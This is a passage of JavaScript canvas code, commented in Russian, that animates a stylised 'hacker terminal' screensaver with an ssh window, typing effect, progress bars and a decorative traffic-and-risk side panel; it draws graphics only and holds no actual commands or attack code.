                s.phase = 'shortpause';
                s.wait = step.kind === 'cmd' ? 0.35 : 0.05;
                return;
            }
            if (s.x > s.winX + s.textW + s.padX) {
                this.nextLine(s);
            }
        }
    },

    frame(s) {
        const { ctx, w, h, t, dt } = s;
        if (s._w !== w || s._h !== h) {
            s._w = w;
            s._h = h;
            this.layout(s);
            /* После ресайза переверстаем: проще начать блок заново */
            if (!s.primed) {
                s.primed = true;
                this.prime(s);
            }
        }

        /* --- продвижение сценария --- */
        if (s.phase === 'waiting') {
            /* Ждём, пока бары не заполнятся */
            let allDone = true;
            for (const b of s.barRows) {
                if (b.done) continue;
                b.p += dt / (b.total / 60);
                if (b.p >= 1) {
                    b.p = 1;
                    b.done = true;
                } else {
                    allDone = false;
                }
            }
            if (allDone) {
                /* Перешагнуть шаг с баром: иначе при возврате в набор он
                 * поставит новый бар и экран зарастёт одинаковыми полосами. */
                s.step++;
                s.charPos = 0;
                s.phase = 'shortpause';
                s.wait = 0.25;
            }
        } else if (s.phase === 'shortpause') {
            s.wait -= dt;
            if (s.wait <= 0) s.phase = 'typing';
        } else if (s.phase === 'typing') {
            /* Скорость печати: 26 симв/с — читаемо, не слишком медленно */
            s.budget = (s.budget || 0) + dt * 26;
            const n = Math.floor(s.budget);
            s.budget -= n;
            if (n > 0) this.typeStep(s, n);
        } else if (s.phase === 'idle') {
            s.idleT += dt;
            if (s.idleT > 2.2) {
                s.idleT = 0;
                s.phase = 'typing';
                s.step = 0;
                s.charPos = 0;
            }
        }

        /* --- фон и окно --- */
        const C = s.colors;
        ctx.fillStyle = C.bg;
        ctx.fillRect(0, 0, w, h);

        /* Мягкое свечение вокруг окна */
        const glow = ctx.createRadialGradient(w * 0.5, h * 0.5, Math.min(w, h) * 0.2, w * 0.5, h * 0.5, Math.max(w, h) * 0.7);
        glow.addColorStop(0, 'rgba(20,70,52,0.18)');
        glow.addColorStop(1, 'rgba(0,0,0,0)');
        ctx.fillStyle = glow;
        ctx.fillRect(0, 0, w, h);

        /* Окно */
        this.roundRect(ctx, s.winX, s.winY, s.winW, s.winH, 10);
        ctx.fillStyle = C.frame;
        ctx.fill();
        ctx.strokeStyle = C.chrome;
        ctx.lineWidth = 1.5;
        ctx.stroke();

        /* Заголовок окна: три точки и имя */
        const dotY = s.winY + s.font * 1.5;
        const dots = ['#ff5f57', '#febc2e', '#28c840'];
        for (let i = 0; i < 3; i++) {
            ctx.fillStyle = dots[i];
            ctx.beginPath();
            ctx.arc(s.winX + s.font * 0.9 + i * s.font * 1.15, dotY, s.font * 0.34, 0, SS.TAU);
            ctx.fill();
        }
        ctx.font = s.font + 'px ui-monospace, monospace';
        ctx.textBaseline = 'middle';
        ctx.fillStyle = C.dim;
        ctx.fillText('root@target — ssh — 120x40', s.winX + s.winW * 0.5 - s.font * 6, dotY);
        ctx.textBaseline = 'alphabetic';

        /* Разделитель под заголовком */
        ctx.fillStyle = 'rgba(90,200,160,0.12)';
        ctx.fillRect(s.winX, s.top - s.font * 1.1, s.winW, 1);

        /* --- накопленный текст --- */
        ctx.save();
        this.roundRect(ctx, s.winX, s.top - s.font * 1.1, s.winW, s.winH - (s.top - s.winY) + s.font * 0.4, 8);
        ctx.clip();
        ctx.drawImage(s.paper, s.winX, 0, s.paper.width, s.paper.height);
        ctx.restore();

        /* --- правая колонка мониторинга --- */
        this.drawSide(ctx, s, t, dt);

        /* --- живые бары поверх полотна --- */
        ctx.font = s.font + 'px ui-monospace, monospace';
        ctx.textBaseline = 'top';
        for (const b of s.barRows) {
            const by = b.y;
            if (by < s.top - s.lineH || by > s.bottom + s.lineH) continue;
            const label = b.label.padEnd(12, ' ');
            ctx.fillStyle = C.dim;
            ctx.fillText(label, s.padX, by);

            const bx = s.padX + 13 * s.charW;
            const bw = Math.min(s.winW * 0.42, 34 * s.charW);
            ctx.fillStyle = C.barBg;
            ctx.fillRect(bx, by + s.font * 0.18, bw, s.font * 0.72);

            /* Заполнение: не монотонное, а с «зубцами» — файл пишется
             * кусками, и процент идёт неровно */
            const eased = b.p < 1 ? Math.pow(b.p, 0.86) : 1;
            ctx.fillStyle = C.barFill;
            ctx.fillRect(bx, by + s.font * 0.18, bw * eased, s.font * 0.72);

            ctx.fillStyle = b.done ? C.ok : C.prompt;
            const pct = String(Math.round(eased * 100)).padStart(3, ' ') + '%';
            ctx.fillText(pct, bx + bw + s.charW, by);
        }
        ctx.textBaseline = 'alphabetic';

        /* --- курсор в месте набора --- */
        const blink = Math.sin(t * 6.8) > -0.35;
        if (blink && s.phase !== 'waiting') {
            ctx.fillStyle = 'rgba(142,245,192,0.8)';
            ctx.fillRect(s.x, s.y, s.charW, s.font * 1.0);
        }

        /* --- сканлайны --- */
        ctx.save();
        ctx.globalAlpha = 0.11;
        ctx.fillStyle = '#000';
        for (let y = 0; y < h; y += 3) ctx.fillRect(0, y, w, 1);
        ctx.restore();

        /* --- нижняя строка окна --- */
        ctx.font = Math.round(s.font * 0.82) + 'px ui-monospace, monospace';
        ctx.fillStyle = C.dim;
        const fy = s.winY + s.winH - s.font * 0.7;
        ctx.fillText(
            'session ' + this.session(s, t) + '   ·   ' + s.typed + ' typed   ·   ' + (s.step + 1) + '/' + SCENARIO.length,
            s.padX, fy
        );
        ctx.textAlign = 'right';
        ctx.fillStyle = 'rgba(126,240,168,0.45)';
        ctx.fillText('ENCRYPTED', s.winX + s.winW - this.padRight(s), fy);
        ctx.textAlign = 'left';

        SS.vignette(ctx, w, h, 0.72);
    },

    padRight(s) {
        return Math.round(s.font * 1.2);
    },

    /* Правая колонка: живая сводка сессии. Числа растут от того, что
     * напечатано, полоски шевелятся от синусов времени — экран занят,
     * но ничего не мигает вразнобой. */
    drawSide(ctx, s, t, dt) {
        const C = s.colors;
        const x = s.sideX;
        const y0 = s.top;
        const hgt = s.bottom - s.top;
        const wS = s.sideW;

        /* Отделитель */
        ctx.fillStyle = 'rgba(90,200,160,0.10)';
        ctx.fillRect(x - s.font * 0.8, y0, 1, hgt);

        ctx.font = Math.round(s.font * 0.86) + 'px ui-monospace, monospace';
        ctx.textBaseline = 'top';
        let y = y0 + s.font * 0.4;

        const head = (txt) => {
            ctx.fillStyle = C.dim;
            ctx.fillText(txt, x, y);
            y += s.lineH * 1.1;
        };
        const row = (label, value, tone) => {
            ctx.fillStyle = C.dim;
            ctx.fillText(label, x, y);
            ctx.fillStyle = tone ? C[tone] : C.cmd;
            ctx.textAlign = 'right';
            ctx.fillText(value, x + wS, y);
            ctx.textAlign = 'left';
            y += s.lineH;
        };
        const meter = (label, v, tone) => {
            ctx.fillStyle = C.dim;
            ctx.fillText(label, x, y);
            y += s.lineH * 0.92;
            const bw = wS;
            ctx.fillStyle = C.barBg;
            ctx.fillRect(x, y, bw, s.font * 0.55);
            ctx.fillStyle = tone ? C[tone] : C.barFill;
            ctx.fillRect(x, y, bw * SS.clamp(v, 0, 1), s.font * 0.55);
            y += s.lineH * 1.15;
        };

        head('SESSION');
        row('host', '10.14.7.31', 'prompt');
        row('port', '2222');
        row('uptime', this.session(s, t));
        y += s.lineH * 0.4;

        head('TRAFFIC');
        /* Скорость гуляет плавно, но привязана к текущему шагу сценария:
         * на архивации и передаче она высокая, на подборе — низкая. */
        const stepIdx = s.step;
        const busy = SCENARIO[stepIdx] && SCENARIO[stepIdx].kind === 'bar';
        const base = busy ? 0.72 : 0.22;
        const up = base + 0.22 * Math.sin(t * 1.3) + 0.08 * Math.sin(t * 3.7);
        const down = 0.18 + 0.16 * Math.sin(t * 0.9 + 2.2);
        meter('up', up, up > 0.6 ? 'ok' : null);
        meter('down', down);
        row('total', (s.bytes = (s.bytes || 0) + dt * up * 12.5, (s.bytes).toFixed(1) + ' MB'), 'ok');
        y += s.lineH * 0.4;

        head('RISK');
        /* Шкала «заметности»: чем дальше по сценарию, тем ниже — следы
         * заметаются. Это красиво совпадает с сюжетом. */
        const progress = s.step / SCENARIO.length;
        const risk = SS.clamp(0.95 - progress * 0.72 + 0.05 * Math.sin(t * 0.6), 0, 1);
        meter('exposure', risk, risk > 0.55 ? 'warn' : 'ok');
        row('traces', (Math.max(0, Math.round(28 - progress * 26))) + ' left', risk > 0.55 ? 'warn' : 'ok');

        ctx.textBaseline = 'alphabetic';
    },

    roundRect(ctx, x, y, w, h, r) {
        ctx.beginPath();
        ctx.moveTo(x + r, y);
        ctx.lineTo(x + w - r, y);
        ctx.quadraticCurveTo(x + w, y, x + w, y + r);
        ctx.lineTo(x + w, y + h - r);
        ctx.quadraticCurveTo(x + w, y + h, x + w - r, y + h);
        ctx.lineTo(x + r, y + h);
        ctx.quadraticCurveTo(x, y + h, x, y + h - r);
        ctx.lineTo(x, y + r);
        ctx.quadraticCurveTo(x, y, x + r, y);
        ctx.closePath();
    },

    session(s, t) {
        const total = 23 * 60 + Math.floor(t);
        const mm = String(Math.floor(total / 60)).padStart(2, '0');
        const ss = String(total % 60).padStart(2, '0');
        return mm + ':' + ss;
    },

    /* Первичное заполнение: прогоняем сценарий «вслепую» до середины окна,
     * чтобы на старте не было пустого терминала. */
    prime(s) {
        let guard = 0;
        while (s.y < s.top + (s.bottom - s.top) * 0.45 && guard++ < 400) {
            const step = SCENARIO[s.step];
            if (!step) {
                s.step = 0;
                break;
            }
            if (step.kind === 'spacer') {
                this.nextLine(s);
                s.step++;
                continue;
            }
            if (step.kind === 'bar') {
                /* В предзаполнении бар сразу готов */
                s.barRows.push({
                    label: step.label,
                    y: s.y,
                    total: step.frames,
                    p: 1,
                    done: true
                });
                this.nextLine(s);
                s.step++;
                continue;
            }
            if (step.kind === 'cmd') this.prompt(s);
            else s.x = s.padX;
            this.put(s, step.text, step.kind === 'cmd' ? 'cmd' : step.kind === 'ok' ? 'ok' : 'out');
            if (step.kind === 'ok') {
                s.pctx.fillStyle = s.colors.ok;
                s.pctx.fillText('✓', s.padX - s.charW * 1.6, s.y);
            }
            this.nextLine(s);
            s.step++;
        }
        /* Дальше печатаем с текущего места, начиная новый блок */
        s.charPos = 0;
        s.phase = 'typing';
        s.x = s.padX;
        s.typed = 0;
    }
});
